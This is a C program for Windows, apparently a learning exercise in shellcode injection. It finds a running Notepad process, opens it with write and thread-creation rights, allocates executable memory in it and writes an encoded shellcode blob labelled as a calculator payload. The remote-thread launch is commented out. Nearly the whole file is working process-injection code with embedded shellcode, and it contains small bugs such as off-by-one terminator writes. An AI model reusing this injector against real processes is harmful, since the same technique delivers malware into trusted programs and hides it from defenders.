#include<stdio.h>
#include<Windows.h>
#define BUFFER_SIZE 255

typedef struct {
    char className[BUFFER_SIZE];
    char windowName[BUFFER_SIZE];
    DWORD notepadProcessId;
    int shouldEndProgram;
}getWindowAndClassName;

    

unsigned char calculatorShellcode[] ="\x48\x31\xc9\x48\x81\xe9\xdd\xff\xff\xff\x48\x8d\x05\xef"
    "\xff\xff\xff\x48\xbb\x34\x81\xe6\x99\xc0\x9d\xd1\x06\x48"
    "\x31\x58\x27\x48\x2d\xf8\xff\xff\xff\xe2\xf4\xc8\xc9\x65"
    "\x7d\x30\x75\x11\x06\x34\x81\xa7\xc8\x81\xcd\x83\x57\x62"
    "\xc9\xd7\x4b\xa5\xd5\x5a\x54\x54\xc9\x6d\xcb\xd8\xd5\x5a"
    "\x54\x14\xc9\x6d\xeb\x90\xd5\xde\xb1\x7e\xcb\xab\xa8\x09"
    "\xd5\xe0\xc6\x98\xbd\x87\xe5\xc2\xb1\xf1\x47\xf5\x48\xeb"
    "\xd8\xc1\x5c\x33\xeb\x66\xc0\xb7\xd1\x4b\xcf\xf1\x8d\x76"
    "\xbd\xae\x98\x10\x16\x51\x8e\x34\x81\xe6\xd1\x45\x5d\xa5"
    "\x61\x7c\x80\x36\xc9\x4b\xd5\xc9\x42\xbf\xc1\xc6\xd0\xc1"
    "\x4d\x32\x50\x7c\x7e\x2f\xd8\x4b\xa9\x59\x4e\x35\x57\xab"
    "\xa8\x09\xd5\xe0\xc6\x98\xc0\x27\x50\xcd\xdc\xd0\xc7\x0c"
    "\x61\x93\x68\x8c\x9e\x9d\x22\x3c\xc4\xdf\x48\xb5\x45\x89"
    "\x42\xbf\xc1\xc2\xd0\xc1\x4d\xb7\x47\xbf\x8d\xae\xdd\x4b"
    "\xdd\xcd\x4f\x35\x51\xa7\x12\xc4\x15\x99\x07\xe4\xc0\xbe"
    "\xd8\x98\xc3\x88\x5c\x75\xd9\xa7\xc0\x81\xc7\x99\x85\xd8"
    "\xa1\xa7\xcb\x3f\x7d\x89\x47\x6d\xdb\xae\x12\xd2\x74\x86"
    "\xf9\xcb\x7e\xbb\xd1\x7a\x9c\xd1\x06\x34\x81\xe6\x99\xc0"
    "\xd5\x5c\x8b\x35\x80\xe6\x99\x81\x27\xe0\x8d\x5b\x06\x19"
    "\x4c\x7b\x50\xb5\x99\x5c\xc0\x5c\x3f\x55\x20\x4c\xf9\xe1"
    "\xc9\x65\x5d\xe8\xa1\xd7\x7a\x3e\x01\x1d\x79\xb5\x98\x6a"
    "\x41\x27\xf3\x89\xf3\xc0\xc4\x90\x8f\xee\x7e\x33\xfa\xa1"
    "\xf1\xb2\x28\x51\xf9\x83\x99\xc0\x9d\xd1\x06"
    ;
;
    

BOOL CALLBACK EnumWindowsProc(HWND hwnd, LPARAM lParam) {
    // want to find notepad - Using its Classname and Window name
    memset((getWindowAndClassName*)lParam, 0, sizeof(getWindowAndClassName));

    //can only use the GetClassNameA, but just try GetWindowTextA 2
    int retValueOfClassName = GetClassNameA(
        hwnd, ((getWindowAndClassName*)lParam)->className, (int)BUFFER_SIZE);
  
    if (retValueOfClassName < 0 || retValueOfClassName > BUFFER_SIZE) {
        printf("An error occured\n");
      ((getWindowAndClassName*)lParam)->shouldEndProgram = -1;
        return FALSE;
    }
    ((getWindowAndClassName*)lParam)->className[retValueOfClassName+1] = '\0';
  
    if (strcmp(((getWindowAndClassName*)lParam)->className, "Notepad") == 0) {

      int retValueOfWindowName = GetWindowTextA(
          hwnd, ((getWindowAndClassName*)lParam)->windowName, (int)BUFFER_SIZE);

      if (retValueOfWindowName < 0 || retValueOfClassName > BUFFER_SIZE) {
        printf("An error occured\n");
        ((getWindowAndClassName*)lParam)->shouldEndProgram = -1;
        return FALSE;
      }
      ((getWindowAndClassName*)lParam)->windowName[retValueOfWindowName + 1] =
          '\0';
      // get window assiocated with the classname and window name
      HWND windowAssocicatedWithClassAndWindowNam =
          FindWindowA(((getWindowAndClassName*)lParam)->className,
                      ((getWindowAndClassName*)lParam)->windowName);
      if (!windowAssocicatedWithClassAndWindowNam) {
        printf("An error occured\n");
        ((getWindowAndClassName*)lParam)->shouldEndProgram = -1; //-1 means end
        return FALSE;
      }
      // get PID from HWND
      DWORD notepadProcessId = 0;
      GetWindowThreadProcessId(windowAssocicatedWithClassAndWindowNam,&notepadProcessId);
      ((getWindowAndClassName*)lParam)->notepadProcessId = notepadProcessId;
      ((getWindowAndClassName*)lParam)->shouldEndProgram = 1; //1 means all good
      return FALSE;
    }
    //printf("Actual className: %s\n", className);
    /*return FALSE;*/

}

int main() {
  getWindowAndClassName input = {0};
  if (EnumWindows(EnumWindowsProc, (LPARAM)&input) == FALSE &&
        input.shouldEndProgram == -1) {
    printf("An error occured\n");
    return -1;
  }
  //if input.shouldEndProgram is 0, then the notepad probably is not even open
  if (input.shouldEndProgram == 0) {
    printf("Notepad is not open\n");
    return -1;
  }
  printf("Notepad processID is: %d\n", input.notepadProcessId);
  HANDLE handleToNotepad =
      OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | SYNCHRONIZE | PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE,
                  input.notepadProcessId);
  if (!handleToNotepad) {
    printf("Unable to retrive handle to notepad");
    return -1;
  }

  LPVOID allocatedRegionInSpecifiedProcess =
      VirtualAllocEx(handleToNotepad, NULL, (SIZE_T)sizeof(calculatorShellcode),
                     MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
  if (!allocatedRegionInSpecifiedProcess) {
    printf(
        "Unable to allocate space in virtual address of specified process\n");
    CloseHandle(handleToNotepad);
    return -1;
  }
  printf("Base Address of allocated Virtual Address space is: %p\n",allocatedRegionInSpecifiedProcess);
  
  SIZE_T numOfBytesWritten = 0;
  WriteProcessMemory(handleToNotepad, allocatedRegionInSpecifiedProcess,
                     (LPCVOID)calculatorShellcode,
                     (SIZE_T)sizeof(calculatorShellcode), &numOfBytesWritten);
  printf("Size of calculator shellcode: %lu\n", sizeof(calculatorShellcode));
  printf("Number of bytes written to allocated region: %lu\n", numOfBytesWritten);

  DWORD threadIdOfThreadCreateInRemoteProcess = 0;
 // HANDLE threadHandleInRemoteProcess = CreateRemoteThread(handleToNotepad, NULL, 0,
 //                    (LPTHREAD_START_ROUTINE)allocatedRegionInSpecifiedProcess,
 //                    NULL, 0, &threadIdOfThreadCreateInRemoteProcess);

 // if (!threadHandleInRemoteProcess) {
 //   printf("Unable to create thread in remote process\n");
 //   CloseHandle(handleToNotepad);
 //   return -1;
 // }
 // printf("Remote thread ID is: %d\n", threadIdOfThreadCreateInRemoteProcess);
 ////handleToNotepad
 // DWORD waitForSingObjRetVal =
 //     WaitForSingleObject(threadIdOfThreadCreateInRemoteProcess, INFINITE);
 // if (waitForSingObjRetVal == WAIT_OBJECT_0) {
 //   printf("Object (Thread of remote process Notepad) signaled\n");
 // } else if (waitForSingObjRetVal == WAIT_FAILED) {
 //   printf("What the fuck...%d\n",waitForSingObjRetVal);
 // } else {
 //   printf("Not sure\n");
 // }

  DWORD waitForSingObjRetVal_ = WaitForSingleObject(handleToNotepad, INFINITE);
  if (waitForSingObjRetVal_ == WAIT_OBJECT_0) {
    printf("Object signaled\n");
  }

  CloseHandle(handleToNotepad);
  //CloseHandle(threadHandleInRemoteProcess);
  return 0;
}